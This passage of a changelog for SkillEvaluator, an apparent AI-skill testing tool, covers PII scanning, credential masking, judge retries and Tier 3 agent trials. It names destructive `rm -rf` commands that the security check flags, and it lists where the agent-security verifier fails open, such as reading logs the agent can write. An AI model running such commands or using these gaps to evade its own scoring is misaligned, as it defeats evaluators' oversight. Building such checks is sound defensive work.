  policy lowers `SCHEMA.file_readable`, the body check reports a LOW finding
  that it could not read `SKILL.md`, as the line-count check already did.
- The code-integrity check keeps failing on a dead or invalid local link or a
  banned package when a `--policy` changes the severity of another finding in
  the same check, such as `HYGIENE.symlink_outside_skill`, including a finding
  in another skill of the same run. Before, the policy dropped those errors and
  the check passed. Reports list them as gate failures, so they also appear
  under BENCHMARK.md's blocking findings, as JUnit `gate_failure` cases and as
  GitHub annotations titled `Code Integrity & Hygiene/gate_failure` instead of
  `.../error`. In a plugin, the gate failure for a bundled skill starts with
  its `[skills/<name>]` label. A dead link's error names the document by its
  path in the skill, such as `references/README.md`, not just its file name.
- Omit incidental OS metadata and Python tool caches from runtime skill copies
  and decoy identities. Decoy manifests use the version-3 runtime digest and
  older selections must be regenerated; publication source hashes are unchanged.
- The Tier 3 verifier retries a judge reply that is cut off on its HTTP
  providers (`openai`, `openai-compatible`, `nv_build`, and `anthropic`): the
  connection closes before the declared length or the chunked body is complete,
  the status line cannot be read, or a reply with no declared length ends
  inside its JSON (in a string or an escape, in `true`, `false`, `null`, or a
  number, or before the closing brace). The retry stays within
  `SKILL_EVAL_LLM_MAX_RETRIES` and the judge's time budget, and counts as one
  retried request under `LLM_JUDGE_RETRY_POLICY=strict`. Such a reply used to
  fail the judge at once and leave its condition unscored. A service that does
  not answer in HTTP, such as another program on a mistyped port, is now
  retried like a connection error before the judge fails. These calls also
  read at most 2 MiB of a reply, failing the judge without a retry on a longer
  one, and cut an error body at 2 MiB. Bedrock and the RAGAS scorer use their
  own clients and are unchanged.
- The Tier 3 verifier keeps the text of a 400 or 422 reply after it checks the
  reply for a rejected response schema. A judge call that sends a response
  schema now shows the provider's message instead of `HTTP 400: Bad Request`,
  and an "invalid model" or "model not found" answer moves it to the next
  configured fallback model, as it already did for a call without a schema.
- Tier 3 masks the exact value of a run credential, even one that matches no
  known key shape, in the files a run keeps: the trial copies, each arm's
  `summary.json` and `result.json` (with the launch errors in
  `execution_errors`), and so the reports built from them. A run credential has
  eight or more characters and is the provider's API key, the value of a
  variable named in `SKILLEVALUATOR_ALLOWED_MCP_SECRETS`, or, from a variable
  passed to Harbor, a credential-named value or the credentials of a URL. It is
  matched as written and in the forms JSON writes it in. A NeMo Gym run does the
  same for the variables Gym receives. The text that Harbor's launcher and
  preflight and the Gym runner write masks every value of four or more
  characters that the run passes, so a value such as `true` erases words there.
  Shorter values, placeholder keys in the collected copies, values escaped twice
  and the paths that `result.json` records are not matched, and an unexpected
  Harbor worker error is printed unmasked. See
  [Masked run values](docs/reports.mdx#masked-run-values) for the exact list,
  the lengths and the other limits.
- `create-eval-dataset` keeps model-written cases when the reply uses any
  code-fence tag (such as `JSON` or `jsonc`) or puts the JSON array after
  prose, including after an unrelated fenced example. Generation no longer
  falls back to template cases for these replies, and `--refine` no longer
  template-refines every case while reporting an LLM refinement. A reply with
  two or more fenced case arrays, even identical ones, is now treated as
  ambiguous instead of using the first one, so it falls back like any other
  unusable reply. A reply with no single clear JSON value still fails as before.
- The Tier 1 PII check reads `.csv` and `.tsv` files in any letter case
  (`A.CSV`), which it skipped, so a skill that bundles a contact list of emails
  or phone numbers could pass. A row that starts with `#` or `//` is scanned.
  Only the card and phone checks read the header (the first record): a
  card-shaped or phone-shaped number is not reported when every column that
  holds it has a header with a timestamp or digest word and no payment word
  (`timestamp_utc`, `epoch`, `sha256sum`), so epoch-microsecond timestamps under
  such a header are not reported as card numbers. The word counts inside a
  longer one, so `hashtag` and `unix_user` are such headers too. Other headers,
  such as `id`, `ts` or `time_us`, are not recognized. A header is not used for
  a quoted field that spans lines, a row of another width or over 65,536
  characters, a file with one column unless its header is a single word, or the
  rows after the first blank row. A header cell that holds `;`, `|` or a tab,
  also when it is quoted, is not read as a timestamp or digest word in a `.csv`
  or a `.tsv`, and neither is a cell that holds a comma in a `.tsv`, because the
  cell shows a table in another delimiter. A comma in a `.tsv` header is a
  trade-off: `Timestamp (UTC, microseconds)` is not a timestamp header there, so
  a card number or phone number under it is reported; write it without the comma
  or accept the values with `--pii-waivers`. A table in any other delimiter,
  such as a colon or spaces, reads as one column, whose header counts only as a
  single word. In a `.csv`, when a name in its header holds a comma
  (`Last, First:Timestamp:Account`), it reads as two columns, and a number under
  the timestamp or digest word is not reported; so is one under a label that the
  comma in a name of a table split on `;`, `|` or a tab leaves in a cell of its
  own (`Account;Name, Timestamp`). In a `.tsv` those headers read as one column,
  so such a number is reported. A payment word such as `card` counts also inside
  a longer word (`creditcard_hash`), and `cc` and `pan` count as whole words
  (`panHash`). In a row whose columns are known, a phrase such as `https://`,
  `Copyright` or `example` hides a value only when it is in the same cell, and a
  match that joins tab-separated cells is read cell by cell: four adjacent
  four-digit cells of a `.tsv` are not read as a card number, and a card or
  phone number in its own cell is reported also next to a cell of digits, but
  one written across cells is not found (a `.txt` file reports it). A row whose
  columns are not known is read as one line. A signed fraction such as `+0.3741`
  is not a phone number; `+3477` and `+1.2345` are still reported. A skill that
  ships a table of numbers under an unrecognized header can fail Tier 1; accept
  a reviewed value with `--pii-waivers`, which covers one value at one place.
- The Tier 1 PII check reads a row of many decimal columns, such as an embedding
  matrix, in time proportional to its length, in any scanned file type, also
  when the row, the two lines before it or the file name hold a soft cue such as
  `location` or `address`. The cue rules decide which rows are reported as GPS
  coordinates, however long they take to scan, so an embedding table whose text
  column says `office` or `address` can have GPS findings in the rows with those
  words and in the two rows after them, unless the row holds a phrase or label
  that the GPS check excepts, such as `version`, `Timestamp`, `vector` or
  `scale`.
- `create-eval-dataset` template generation reads an EVAL.md heading whose
  subject is notes, such as `## Prompt notes`, `## Scenario notes` or
  `## Notes on prompts`, as notes instead of questions or behaviors, so a note
  no longer becomes the eval prompt or an assertion. It also reads
  `## Behaviours` as behaviors, so those lines stay assertions.
- `tier3 validate-grader` reports a Wilson 95% interval that contains an
  observed rate of 0 or 1. Floating-point rounding could leave a lower bound
  such as `5.6e-17` above a rate of 0, or an upper bound of
  `0.9999999999999999` below a rate of 1, in `grader-validation.json`.
- Attribute salvaged Tier 3 behavior scores to the model that supplied the
  recovered verdicts, so a later unusable reply cannot change mixed-judge
  exclusions from skill lift comparisons.
- With `--stop-on-pass`, a Tier 3 attempt that failed with a rate limit, a
  provider overload, a closed provider connection or a network failure
  (`ApiRateLimitError`, `ApiOverloadedError`, `ApiConnectionClosedError` or
  `NetworkConnectionError`) no longer fails its agent when a later attempt of
  the same case passes, even when its agent log shows the provider error
  (such as `API Error: 429`). An agent timeout was already recovered this way
  by any later scored attempt, and a recovered timeout whose agent log shows a
  failure marker still fails. Before, the agent's with-skill score was
  withheld and the run failed even though the retry had run and scored. The
  failed attempt is never scored and stays in `recovered_trial_failures` under
  its own type. The HTML **Attempt Details** row reads `A1: transient failure,
  recovered`, the reports count it as a failed attempt, not a timeout, and
  `tier3 evaluate` says that Harbor typed it as a transient provider or network
  failure. Harbor picks these types by matching the failed command's output
  (the whole event stream for OpenCode, only the error events plus stderr and
  non-JSON lines for Codex and Claude Code), so an agent command that exits
  non-zero after output that matches one of the patterns, such as
  `Connection refused` in a tool result, is recovered like a provider failure.
  A recovered attempt uses one of the case's planned attempts, so the pass
  condition keeps it from changing the case's pass@k, but the overall score and
  its lift count scored attempts only.

  A transient failure is not recovered, and the agent fails with its own
  errors, when the case never passes; when the failed attempt recorded no
  verifier result; when it recorded no `security` reward or one below 1.0, a
  finding that includes the 0 the verifier records for an attempt with no
  trajectory and no agent log it can rebuild one from (a failure before the
  first model turn that leaves it nothing to read, an agent that deleted,
  emptied or renamed its own log or replaced an OpenCode or Codex log with
  error events only) and the missing reward of a verifier that stopped on an
  invalid environment, such as a skill script that imports a module nothing
  installs; or when its
  `agent/nvidia-build-bridge.log` holds `error=request_budget_exhausted`, the
  evaluator's own cap on model requests, which Harbor also types as a rate
  limit. A `security` reward of 1.0 is taken as the verifier computed it from
  files the agent can write (a Claude Code log that holds only its error line
  scores it), and a tool call in an OpenCode turn that never finished is not in
  the trajectory it scans. A transient failure is also not recovered when the
  agent log reports an authentication, missing-key or model problem or a status
  of 401 to 405, or a quota or billing problem in a string that also holds a
  failure marker such as `API Error:`, and the agent fails with that reason as
  its error. Only what the provider reported counts: the reason of a one-step
  startup trajectory, the `error`, Codex `turn.failed`, Claude Code `result`
  with `is_error` true, flagged API-error and `api_retry` events and a Pi
  message that stopped with an error, in `claude-code.txt`, `codex.txt`,
  `opencode.txt`, `hermes.txt` and `pi.txt`, and every line that is not a JSON
  object. `404 Not Found` in a tool result or a test that prints
  `Unauthorized` does not count (a Hermes log is plain text, so such a line in
  it does). Harbor's own exception message is not read. These limits fail
  open: a quota or billing word (`insufficient_quota`, `credit balance is too
  low`, `Payment Required`) or a bare 402 to 405 is found only in a string that
  also holds a failure marker (or in a numeric status field), so a quota message
  without one is recovered; the first such string of an event is the only one
  read, a reason is cut to 600 characters, a log over 5 MiB is not read, and
  `ResourceExhausted` stays transient. Every other failure
  (non-zero agent exit, authentication, model, usage-limit, setup or verifier
  errors) and every run without `--stop-on-pass` still fails, and a baseline
  with a recovered transient failure beside agent timeouts is still not
  tolerated by `--tolerate-baseline-timeouts`. An agent log line of JSON nested
  deeper than Python's recursion limit no longer aborts collection with
  `RecursionError`.
- Reject ambiguous LLM replies with another JSON object after a Markdown-fenced
  answer instead of silently accepting the first object. A single fenced answer
  followed by explanatory prose remains accepted.
- The api-caller reference skill's `call_api.py` adds `--params` to a
  `--url` query before its `#fragment`. They were appended after the
  fragment, so `--url "https://api.example.com/items#top"` with
  `--params '{"limit": 5}'` requested `/items` without `limit=5`.
- The api-caller reference skill's `call_api.py` reports an unknown
  `--operation` with its usual JSON error and exit code 1 when the spec's
  `paths` is `null` or not an object. It stopped with an `AttributeError`
  traceback. `parse_openapi.py` already lists such a spec with no operations.
- The api-caller reference skill's `call_api.py` sends `--params` booleans as
  `true`/`false`, a list as one `key=value` pair per item (`tags=a&tags=b`),
  and leaves out `null` values, both for `--url` and for an OpenAPI
  operation's query string. They went out as Python values, `True`, `None` and
  `tags=%5B%27a%27%2C+%27b%27%5D`, which APIs reject or misread.
- The api-caller reference skill's `call_api.py` decodes a response body that
  is not valid UTF-8 with the charset its `Content-Type` declares. It only
  tried UTF-8, so an HTTP 200 reply declared `charset=ISO-8859-1` with a
  non-ASCII character was reported as a failure with a decode error and no
  body, and a non-UTF-8 error body was dropped. A valid UTF-8 body is still
  decoded as UTF-8 whatever charset it declares.
- The api-caller reference skill reads a JSON response or OpenAPI spec that
  starts with a UTF-8 byte order mark. `json.loads` rejects the mark, so
  `call_api.py` returned such a JSON body as a string and reported
  `Failed to fetch OpenAPI spec` for such a spec, and `parse_openapi.py`
  failed with `Unexpected UTF-8 BOM`. The caller also removes a leading
  UTF-8 byte order mark from plain text and other non-JSON response bodies,
  including error responses.
- The Tier 1 SkillSpector LLM security scan forwards
  `SKILL_EVAL_LLM_EXTRA_HEADERS` for the `openai-compatible` provider.
  This lets gateways that require a routing header accept scan requests.
  Header-routed scans use SkillSpector's `openai_compatible` adapter with
  the pinned release's OpenAI model registry, preserving per-model input
  and output token limits. An explicit `SKILLSPECTOR_MODEL_REGISTRY` still
  takes precedence. Header forwarding requires SkillSpector 2.13.5 or
  later. Managed installs and the Tier 1 CI image pin 2.13.7.
- Retained Tier 3 baselines are invalidated when a staged file or directory's
  owner permissions or kind changes, including a script losing its executable bit or
  an input directory becoming read-only with unchanged contents. The digest also
  records group and other permissions that survive staging for task inputs,
  copied repository files, linked context, reference/workspace skills, custom or
  native environment payloads, and dedicated native verifier build contexts.
  Non-root Docker access changes invalidate reuse.
  Newly generated runtime directories use mode 0755 and Dockerfiles use 0644;
  copied authored modes are preserved, including Dockerfile/Compose controls
  that can be copied into the runtime and projection roots used by local execution.
  Other generated metadata and symlinks retain owner-only hashing to avoid
  staging-umask and platform noise.
  Digests carry a `sha256-v2:` format prefix, and comparisons against older
  identities explain that the source predates the current task-tree format.
  Baseline reuse requires a fresh no-skill baseline for runs that recorded the
  older task-tree digest format. `tier3 evaluate --compare-to` and `tier3 compare-versions` also
  require re-evaluating the prior revision's retained with-skill result in the new
  format; refreshing only the no-skill baseline does not make an old-format
  with-skill result comparable to a new run.
- GPT-5 and GPT-6 reasoning deployments behind Azure OpenAI's `openai-compatible`
  provider (`https://<resource>.openai.azure.com/openai/v1` or
  `https://<resource>.cognitiveservices.azure.com/openai/v1`) send
  `max_completion_tokens` instead of `max_tokens`, matching what native OpenAI
  reasoning models already required. Previously only the literal
  `api.openai.com` endpoint got this treatment, so Tier 2/3 requests against an
  Azure-hosted reasoning deployment failed with `unsupported_parameter:
  max_tokens`. A deployment with an arbitrary name (for example `judge-prod`)
  isn't recognized as a reasoning model by name alone; set the new
  `SKILL_EVAL_LLM_REASONING_MODEL` to the underlying model (for example
  `gpt-5-mini`) to get the same request shaping -- `max_completion_tokens` and
  no custom `temperature` -- without renaming the deployment.
  `SKILL_EVAL_LLM_MODEL` keeps going out on the wire unchanged, and the override
  is bound to that one deployment: a distinct judge model or fallback model on
  the same gateway keeps its own identity. Applies to the shared public-provider
  client and both Tier 3 judge paths (the in-process judge and the sandboxed
  Harbor judge).
- Advisory script lint reports a Python parser recursion limit for the affected
  file and continues checking the remaining scripts, preserving their findings
  instead of aborting the entire lint result.
- Context deduplication stops expanding nested shell functions when the skill or
  aggregate bundle chunk limit is exceeded, before creating embeddings. Oversized
  scans retain their incomplete status without first allocating every overlapping body.
  Saved report counts (`work_limit.actual`, `actual_chunks`, and `chunks_collected`)
  now record the first excess chunk (limit + 1), rather than the offending file's
  complete chunk count.
- Tier 3 pass summaries group recovered timeout attempts once instead of
  rescanning every recovery for every case. Pass rates and the accounting of
  recovered, missing, and intentionally skipped attempts stay unchanged.
- Quality scoring reports unreadable or non-UTF-8 manifests per skill and
  keeps quality results for healthy members of the same directory. Unreadable
  members, including manifests that disappear after discovery, fail validation
  without receiving a numeric quality score.
- The text-analyzer reference skill counts a word in curly or low (`„` `‚`)
  quotes, guillemets or Markdown `*` emphasis as the word itself in its top
  words. Only ASCII quotes and brackets were stripped, so `yes` in curly
  quotes or guillemets, or written `**yes**`, was counted apart from `yes`.
  Asterisks are stripped only in matching pairs, so `*args` keeps its own.
- Parallel catalog validation records worker exceptions, abrupt worker exits,
  and rejected jobs as failed members in the catalog summary. Completed
  members keep their reports, and the command still fails the validation gate.
- The text-analyzer reference skill rejects `--file ""` with a usage error
  and exit code 2. An empty path fell through to the inline-text branch and
  stopped with an `AttributeError` traceback.
- The text-analyzer reference skill ignores a UTF-8 byte order mark at the
  start of a `--file`, as Windows editors and PowerShell 5 write it. The mark
  previously split `hello hello world` into two separate entries for `hello`
  with one occurrence each. It also inflated the character count and average
  word length.
- Concurrent Tier 2 verdict requests initialize one shared provider SDK
  client and connection pool. Initialization failures remain retryable, and
  completion requests continue to run concurrently.
- Declarative `output_matches` preflight reports regex compiler limits as
  invalid-pattern diagnostics. Deep nesting, oversized repetition counts, and
  decimal-conversion limits no longer abort dataset validation or coverage.
- Full validation runs use distinct report basenames even when they finish at
  the same time, preserving each run's JSON, HTML and other selected reports.
  The UTC timestamp changes from 14 to 20 digits (`YYYYMMDDHHMMSSffffff`),
  followed by a hyphen and a 12-character random hexadecimal run ID. Tools
  parsing report basenames must accept `skillevaluator-output-<timestamp>-<run-id>`;
  existing `skillevaluator-output-*` globs still match.
- NeMo Gym rollout ingestion reads JSONL incrementally instead of retaining
  whole-file text copies alongside parsed rows. A row beyond the JSON decoder
  nesting limit is reported as unreadable while healthy rows remain available.
- The api-caller reference skill's `call_api.py` fills OpenAPI path parameters
  from JSON `--params` in the OpenAPI `simple` style: booleans as `true`/`false`
  and a list joined with commas (`a,b`). They went out as Python values, so
  `{"id": true}` requested `/items/True`. A `null`, empty-list or object path
  value is now an input error instead of `/items/None`, and so is a value that
  encodes to an empty segment, such as `""` or `[""]`, which gave `/items/`.
- The Bedrock provider sends no `temperature` when the model is an application
  inference profile ARN, which names no model. Claude Opus 5.5 behind such a
  profile rejected every request with HTTP 400.
- The Tier 1 PII check reads source files (`.c`, `.cc`, `.cpp`, `.cu`, `.go`,
  `.java`, `.js`, `.jsx`, `.rb`, `.rs`, `.ts`, `.tsx`) and extensionless Python,
  `sh`, `bash`, or `zsh` scripts that start with a `#!` line, in addition to the
  file types it already read. Personal paths, emails, and other PII in those
  files were not reported, so a skill that ships them can now fail Tier 1. A
  line that starts with a comment marker is skipped (`#` in Python, shell, and
  Ruby, `//` in the other languages); block comments are scanned. Accept a
  reviewed value with `--pii-waivers`.
- The api-caller reference skill's `parse_openapi.py` lists an operation whose
  `summary`, request body `content`, `application/json` media type or body
  schema `required` is `null`. Each stopped the run with a traceback, so no
  operations were listed. A null summary is listed as `""`, a body with null
  content as `{"type": "object"}` like a body without content, and a
  `required` that is not a list marks no field as required.
- The PII check scans a long line of dot-separated numbers, such as SVG path
  data in a minified bundle, that holds many IPv4-shaped values: a 25 KB line
  takes a few seconds. The time grows with the square of the line length, so a
  single line of several hundred kilobytes of such numbers, or with thousands
  of comma-separated decimals, can take a minute or more. A version number
  inside a package file name (`pkg-1.2.3.4.whl`) is still not reported as an IP
  address, but one after a `?` or `#` in a package URL
  (`pkg-8.8.8.8.whl?v=8.8.8.8`) now is, as a medium finding that does not block
  by default.
- Tier 3 keeps a scored Codex trial whose `codex.txt` holds an `error` event, such
  as a reconnect notice that quotes `401 Unauthorized`, inside a turn that goes on
  to complete: a completed turn is read as recovered, whatever the event says (an
  authentication or `model_not_found` message included). The forgiven event is
  not reported; the Harbor job's own `codex.txt` still holds it, and so does the
  collected copy, which comes from `agent/codex.txt` or, when `agent/` has no
  `codex.txt` or `agent` is a link or not a directory, from a trial-root
  `codex.txt`. An `error` event whose text matches a failure pattern, outside a
  turn or in a turn that fails or never completes, still makes the trial an
  agent runtime failure, and a failure Harbor recorded for the trial still
  excludes it. Other agents' logs are read as before, except that a log line the
  JSON reader rejects for an over-long integer or deep nesting is now treated as
  a non-JSON line instead of aborting result collection.
- Tier 3 collects an agent's text log that a trial keeps at its root, such as
  `codex.txt` or `opencode.txt`, into the trial's collected artifacts when
  `agent/` has no log of that name, or when `agent` is a link or not a directory,
  as it does a log under `agent/`. A log under a usable `agent/` is the only one
  collected, even when it is skipped (a link, over the bound, unreadable, or in a
  directory that cannot be searched, which `artifact_manifest.json` records), and
  the same redaction, size bound and regular-file check apply. A trial-root log
  that is a link or over the bound is left out and recorded there too.
  `trajectory.json` is still collected from `agent/` only.
- Folder-level Tier 1 reports keep the advisory findings and warnings of a
  skill that passes. `pii-scan` and `security-scan` on a folder of skills, and
  `validate --type rules` or `--type workflows` on a folder that holds
  `SKILL.md` skills, listed them only for skills that failed, so a folder whose
  skills each had a medium finding reported none and zero severity totals. The
  findings now appear with the skill's name in brackets before the path and
  count in the severity totals. SARIF and JUnit reports and GitHub annotations
  place them at the skill's own file and line, such as `my-skill/SKILL.md`, and
  the JSON finding records the skill's folder, relative to the scanned folder,
  as `metadata.collection_skill_path`, so two skills with the same name stay
  two locations. The warnings of the other per-skill checks, such as a missing
  license, are listed the same way. A skill still passes or fails as before,
  and so do its HTML card and its `passed` entry in the JSON `skills` list: a
  skill with only advisory findings reads as passed with them listed, and one
  with a finding that blocks, such as one a policy raised to high, as failed.
  Its row reads `All checks passed`, or
  `No blocking findings before policy (N advisory finding(s) listed separately)`
  when it has advisory findings. `validate --type rules` and `--type workflows`
  apply a policy after that row is written, so a policy that raises such a
  finding to high can fail a folder run that passed; `pii-scan` and
  `security-scan` apply no policy. With `--llm-verify` the verifier now
  receives these findings too, without the file excerpt and line text that a
  single skill gives it, so a folder run that passed without calling it is
  `INCOMPLETE` (exit 1) when a verdict is missing, as for a single skill.
  `validate` on a folder of skills checks each skill as its own job and is
  unchanged, as is a folder of rules files without `SKILL.md`.
- The Tier 3 Security check no longer scores `0.0` for regenerable cache cleanup
  that is one command of a plain sequence, as in `rm -rf .pytest_cache && pytest -q`,
  or a `find . -name __pycache__ -exec rm -rf {} +` command, and it counts
  `.ipynb_checkpoints` as a regenerable cache. A relative path counts only where
  the directory is known to be under `/workspace` or `/app`; for a native Harbor
  task without an `[environment]` `workdir`, only the absolute `workdir` or `cwd`
  of the call gives that directory. A `workdir` or `cd` target whose name holds
  spaces, such as `/workspace/My Project`, is a known directory, and a `cd` in a
  quoted message, such as `printf '%s\n' 'Run cd docs [optional]'`, does not
  leave the directory unknown. Each other command of the sequence keeps
  its own findings, and pipelines, groups, redirections, wrappers such as `sudo`
  or `sh -c`, and traces that create links keep the finding.
- The Tier 1 schema check no longer treats a `# comment` inside a fenced code
  block or an HTML comment, or a `#` heading that renders empty such as
  `# <!-- Draft title -->`, as the SKILL.md title, so a skill without a visible
  `# Title` heading gets the HIGH `body_heading` finding again.
- `validate`, `quality-check`, `rubric-eval` and the pre-commit hooks reject a
  `--min-score` outside 0 to 100 with a usage error (exit `2`), as `tier1` already
  did. A negative value previously turned the quality gate off and still passed.
- The FILE CHANGES evidence given to Tier 3 judges shows a deletion made with
  `Edit` or `MultiEdit` (`new_string: ""`), as it already did for OpenCode's
  `edit` and `multiedit`. The entry listed only the file path, so a judge could
  not tell a deletion from an edit whose replacement text was missing.
- The api-caller reference skill's `parse_openapi.py` lists an operation whose
  JSON request body uses an OpenAPI 3.1 boolean schema, for the body or for a
  property, or a property with a null `description`. It stopped with a
  traceback instead, so no operations were listed. A boolean schema is listed
  as `"schema": true` or `"schema": false`, as for parameters.
- The api-caller reference skill's `parse_openapi.py` lists a spec whose
  `info` or `paths` is `null` or not an object, and an operation whose
  `parameters` is `null` or not a list, or whose `requestBody` or body
  `properties` is a string or a list. Each stopped the run with a traceback.
  Such `info` reads as missing, such `paths` as no operations, operation
  `parameters` as none (path-level parameters still apply), a `requestBody`
  as no body, and `properties` as a schema without properties. Non-object
  items in a `parameters` list are skipped. A spec that is not a JSON object
  now exits with the usual `Invalid input` error, and a Swagger 2.0 `schemes`
  list holding a list or an object is treated like one with no HTTP or HTTPS
  scheme.
- The Markdown report's Passed count and result headings follow each result's
  status. A completed Tier 3 run with a FAIL verdict, or a graded result with a
  confirmed failure, is no longer counted as both passed and failed or headed
  with ✅, and an INCONCLUSIVE Tier 3 run counts as incomplete instead of
  passed.
- The body under each Markdown result heading follows the result's status too.
  A result that is stored as passed but whose verdict, gate or blocking finding
  fails it no longer lists its checks as `[OK]` or its findings as non-blocking;
  it shows its errors and findings table, without the error and warning counts
  it stored while it passed, and the line on referenced artifacts SkillSpector
  could not completely inspect.
- The calculator reference skill reports a conversion or percentage whose
  number or result is beyond the floating-point range (about 1.8e308) as
  `Error: number is outside the floating-point range` or
  `Error: result is too large`, as arithmetic does. It printed `inf` or `nan`
  instead, such as `inf celsius = inf fahrenheit`.
- A Tier 3 run that the run budget stopped before all planned attempts ran is
  incomplete, not passed, when both arms produced scores and it is stored as
  passed. Markdown heads and counts it as incomplete, the HTML report no longer
  counts it as passed, and its result `status` in the JSON report reads
  `incomplete`. With `--block-on-agent-eval`, the run's `overall_status`, badge
  and headlines read incomplete instead of failed; the exit code is still `1`.
  The terminal table gives the budget reason, and when Tier 3 is advisory the
  detailed Tier 3 block under the table is no longer printed. The `jq` check in
  the CI guide that fails on an incomplete result now fails for such a run. A
  failed run that the budget also stopped still reads as failed. JSON reports
  written before this change still load and read the run as incomplete; earlier
  versions reject a report written by this one, so update a separately pinned
  evaluator image and CI tools together.

- The repository link for a report target keeps the port of an HTTPS `origin`
  that carries credentials, such as
  `https://user:token@gitlab.example.com:8443/group/repo.git`. It read the URL
  as an SSH `user@host:path` remote and linked to
  `https://gitlab.example.com/8443/group/repo`.
- Preserve literal backslashes in POSIX file names in SARIF and JUnit report
  locations, matching GitHub annotations while retaining Windows-style input support.
- JUnit reports preserve leading and trailing whitespace in filenames. JUnit
  and GitHub annotations now point to the correct file and line when a name
  consists only of whitespace.
- Retain destructive-command findings when a recursive `rm` receives its first
  deletion target through a backtick substitution, while preserving force-only
  cleanup and unrelated command arguments.
- Tier 3 runs Codex with `reasoning_effort=high` only for GPT-5 and GPT-6
  models, chosen from the model name, or with the `openai-compatible` provider
  from `SKILL_EVAL_LLM_REASONING_MODEL` for the deployment in
  `SKILL_EVAL_LLM_MODEL`. Every other model, such as Qwen
  behind an OpenAI-compatible gateway, runs at Codex's default effort, so its
  Codex results are not comparable with earlier releases. A model that rejects
  `high` failed every trial before the agent started, so no attempt was scored.
- A policy overlay that lowers one Bandit finding, such as
  `"BANDIT.B113:request_without_timeout": low`, no longer turns the other
  blocking MEDIUM Bandit findings of that check into warnings. A finding that
  Bandit rates MEDIUM with MEDIUM or HIGH confidence, such as `B301` for
  `pickle.loads`, fails the check, but once an overlay changed any finding of
  the check it became a warning and the run passed.
  Lowering that finding itself to `low` still makes it advisory, as does
  lowering a finding that Bandit rates HIGH to `medium`. Setting a finding
  that Bandit already rates MEDIUM to `medium` changes nothing, also under
  `"BANDIT.*": medium`, so a blocking one keeps blocking; use `low` to accept
  it. Each Bandit finding records Bandit's confidence as `bandit_confidence`
  in its metadata, and a MEDIUM finding with MEDIUM or HIGH confidence also
  records `fail_on_medium: true`.
- `create-eval-dataset` and autopilot no longer write an LLM-generated case ID
  that `tier3 validate` and Tier 3 runs reject: a repeated ID, IDs that differ
  only in case such as `demo-001` and `DEMO-001`, an ID ending in `.`, or a
  Windows device name such as `con`. Such a reply now counts as invalid, like
  any other malformed generation, and the command falls back to template cases
  with a warning.

- A pinned requirement that pip-audit skips is warned about once instead of
  twice: the "did not return evidence for every requested pin" warning no
  longer repeats the "pip-audit skipped" warning.

### Documentation

- The scanner readiness guide explains first-run provisioning of missing
  scanners. The Tier 1 reference explains why SkillSpector runs in a separate
  environment outside the SkillEvaluator package's dependencies.
- The CI guide says how to require that a tier ran: `validate --tiers 1,2`
  without an embedding provider exits `0` with Tier 2 skipped, even with
  `--block-on-dedup`, and that a check of the saved reports cannot show that
  Tier 3 executed, which takes `--block-on-agent-eval`. The Tier 2 pages list
  which checks `validate` runs for a skill, a folder of skills and a bundle.
  The Tier 3 pages explain the four Harbor timeouts, the judge time budget and
  where Harbor stages its tasks and jobs. The Metrics Reference says where
  `token_efficiency` is written, and the agent pages name the default agent for
  every provider. The Tier 1 reference describes the code-integrity rules and
  the "Plugin static checks" section, and the custom-grader pages list all 22
  reserved metric names and point benchmark conversion at the bundled
  `create-custom-grader` skill.

## 1.4.0 - 2026-12-02

- Group Tier 1 bundle reports by bundle checks and effective member skills.
  Tier 2 reports identify catalog targets and distinguish completed context
  checks from unavailable, skipped, and incomplete comparisons. A missing,
  malformed, or incompatible requested plugin catalog now makes `dedup-scan` exit 1.

- Keep the bundle's static preflight evidence when `tier3 view` rebuilds a
  missing HTML report. Open on the live evaluation, show static preflight
  status separately, and use bundle labels for unavailable arm scores.
  Redact credential-bearing hook targets. Rebuilt scored reports reject
  runtime evidence from another run and explain when saved evidence is
  unavailable.
- Explain unverified activation in completed Tier 3 reports. The CLI shows
  that evaluation completed when it has an inconclusive activation result.

### Added

- Native bundle evaluation accepts packages containing only hooks, LSP servers,
  or supported settings when a selected native adapter can stage them. Each
  agent's native plan must support a present component; unsupported plans are
  refused in native mode or fall back in auto mode with the reason recorded.
  Packages with no runnable plan stop before any trial, naming their components
  and the selected agents' loading modes. Native refusal messages also retain
  the reasons that a package is incomplete.
- Report an advisory paired case-bootstrap interval and contributing case counts
  for Tier 3 skill interactions. Scores and verdicts retain their existing definitions.
- `validate --skillspector-baseline-for UNIT FILE` selects a reviewed
  SkillSpector baseline for one bundle scan unit. Use `.` for the bundle root
  or the exact bundle-relative skill directory for a member.
- The reusable Tier 1 workflow can opt in to uploading complete full-scan
  SARIF results to GitHub Code Scanning with a caller-selected category.
- `validate` takes the bundle run options of `tier3 evaluate-plugin`:
  `--plugin-load`, `--lift-mode`, `--probe-mcp` (with `--no-probe-mcp`),
  `--probe-mcp-env` and `--trial-retries`. Both commands declare them once, and
  `validate` forwards `--repo-root` to a bundle's Tier 3 run. A bundle that does
  not run Tier 3 ignores them, and any other target refuses them with exit status
  2. See [Use it in the combined gate](docs/bundle-evaluation.mdx#use-it-in-the-combined-gate).
- `tier3 evaluate-plugin --trial-retries 0..5` runs the evaluation again, up to
  that many times, when every trial of every arm failed only because an agent's
  setup could not reach the network. Any other failure is never retried. The
  option overrides `harbor.trial_retries` in `evals/config.yml`, which was the
  only way to set it.
- `skillevaluator.reporting` exports `load_plugin_runtime_report`, which reads
  the runtime evidence a saved bundle run keeps;
  `render_plugin_runtime_reports`, which renders the standard reports with a
  bundle run's static and runtime evidence; and `render_plugin_static_reports`,
  which renders them with a bundle's static evidence only. Importing the package
  still needs only the base install.

### Changed

- Retained-run history avoids quadratic directory membership scans when
  combining completed runs and incomplete reservations. Existing chronological
  ordering and directory eligibility checks are preserved.
- Bundle Code Integrity & Hygiene resolves `${CLAUDE_PLUGIN_ROOT}` Markdown
  links against the staged package and reports missing or unsafe local links
  as blocking findings with package-relative paths.
- The GitLab CI guide explains how to run Tier 1 on the packaged plugin from
  a build job. The reusable skill job selects individual skills.
- `validate` on a bundle now runs the live bundle workflow of
  `tier3 evaluate-plugin` when Tier 3 is requested (`--tiers 1,3`, `--tier3` or
  `--full`), in place of an advisory skip or a run shaped for a skill. This is a
  paid run. Tier 3 stays advisory unless `--block-on-agent-eval` is set, and a
  refused run or an incomplete package fails the gate only then. The combined
  JSON, HTML, Markdown, SARIF and terminal reports label the run as a bundle's and
  carry its retained runtime evidence. When Tier 3 runs, `validate` also writes a
  `BENCHMARK.md` card for the bundle to the report directory, and the run
  directory keeps `tier3-benchmark.md`. `--autopilot`,
  `--include-skills` and `--copy-repo` are refused for a bundle when Tier 3 is
